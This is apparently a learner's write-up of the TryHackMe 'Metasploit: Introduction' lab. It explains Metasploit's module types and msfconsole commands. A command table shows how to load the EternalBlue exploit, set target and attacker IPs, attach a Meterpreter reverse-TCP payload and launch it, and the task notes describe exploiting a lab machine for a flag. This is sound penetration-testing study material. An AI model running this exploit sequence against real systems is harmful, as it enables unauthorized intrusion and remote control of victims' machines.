# TryHackme

# TryHackMe: Metasploit: Introduction

**Date:** 12-12-2026
**Room Link:** [https://tryhackme.com/room/metasploitintro](https://tryhackme.com/room/metasploitintro)

**Category:** Exploitation Basics / Penetration Testing Frameworks

---

## 🎯 Summary

Learning the fundamentals of the **Metasploit Framework**, including its core architecture and module types, navigating the interactive `msfconsole` command-line interface, searching and configuring modules, setting parameters (`RHOSTS`, `LHOST`), and launching exploits against target systems.

---

## 🔑 Key Concepts & Notes

1. **Metasploit Framework:** An open-source penetration testing platform used for vulnerability validation, exploit development, payload delivery, and post-exploitation tasks.
2. **Main Components & Modules:**
    - **Auxiliary:** Scanning, fuzzing, sniffing, and enumeration modules that do not deliver a payload.
    - **Exploits:** Code designed to take advantage of a specific vulnerability on a target system.
    - **Payloads:** Code that runs on the target system after successful exploitation (e.g., Meterpreter, reverse shells, bind shells — categorized as Singles, Stagers, and Stages).
    - **Encoders & NOPs:** Tools to obfuscate payloads against basic signature detection and maintain payload alignment/stability.
    - **Post:** Modules executed after gaining initial access for privilege escalation, credential harvesting, and lateral movement.
3. **Msfconsole:** The primary interactive command-line interface for managing Metasploit modules, configuring options, and running background jobs/sessions.
4. **Working with Modules:** Searching modules (`search`), loading them (`use`), inspecting required variables (`show options`), setting target/attacker parameters (`set`), and launching the module (`exploit` or `run`).

---

## 🛠️ Commands, Modules & Parameters

| Command / Parameter | Syntax / Example | Description (কাজের বিবরণ) |
| --- | --- | --- |
| Launch Msfconsole | `msfconsole` / `msfconsole -q` | Starts the Metasploit interactive CLI (`-q` skips the startup banner) |
| Search Modules | `search ms17-010` / `search type:exploit smb` | Searches for exploits, auxiliary scanners, or payloads by keyword or type |
| Select Module | `use exploit/windows/smb/ms17_010_eternalblue` | Loads a specific module into the active context |
| View Module Info & Options | `info` / `show options` | Displays module documentation, required parameters, and default values |
| Set Target / Local IP | `set RHOSTS 10.10.10.5` / `set LHOST 10.8.0.2` | Configures remote target IP (`RHOSTS`) and attacker listener IP (`LHOST`) |
| Set Global Variable | `setg LHOST 10.8.0.2` | Sets a parameter globally across all modules during the session |
| Select Payload | `set PAYLOAD windows/x64/meterpreter/reverse_tcp` | Assigns a specific payload to execute upon successful exploitation |
| Run / Exploit | `exploit` / `run` / `exploit -z` | Launches the module (`-z` runs the resulting session in the background) |
| Exit Module Context | `back` | Leaves the currently loaded module and returns to the main `msfconsole` prompt |

---

## 🚩 Flag / Lab Solution Notes

- **Task 1 (Introduction to Metasploit):** Read the room overview introducing the Metasploit Framework (Community vs. Pro editions) and its role in penetration testing.
- **Task 2 (Main Components of Metasploit):**
    - Explored the directory structure and functionality of Auxiliary, Encoders, Evasion, Exploits, NOPs, Payloads (Singles, Stagers, Stages), and Post modules.
- **Task 3 (Msfconsole):**
    - Practiced launching `msfconsole` and executing standard Linux shell commands directly inside the Metasploit prompt.
    - Reviewed core console navigation commands (`help`, `search`, `use`, `info`, `back`, `clear`).
- **Task 4 (Working with Modules):**
    - Loaded an exploit module, inspected `show options` and `show payloads`, configured `RHOSTS` and `LHOST` using `set`, and executed `exploit` to gain access and retrieve the flag.
- **Task 5 (Summary):** Completed the Metasploit: Introduction room overview.

---

## 💡 What I Learned

- The structure and purpose of Metasploit's core module categories (Exploits, Payloads, Auxiliary, Post, Encoders).
- How to efficiently search, select, and configure modules inside `msfconsole` using `search`, `use`, `show options`, and `set`.
- Understanding key exploitation variables like `RHOSTS`, `RPORT`, `LHOST`, and `LPORT` to successfully deliver payloads.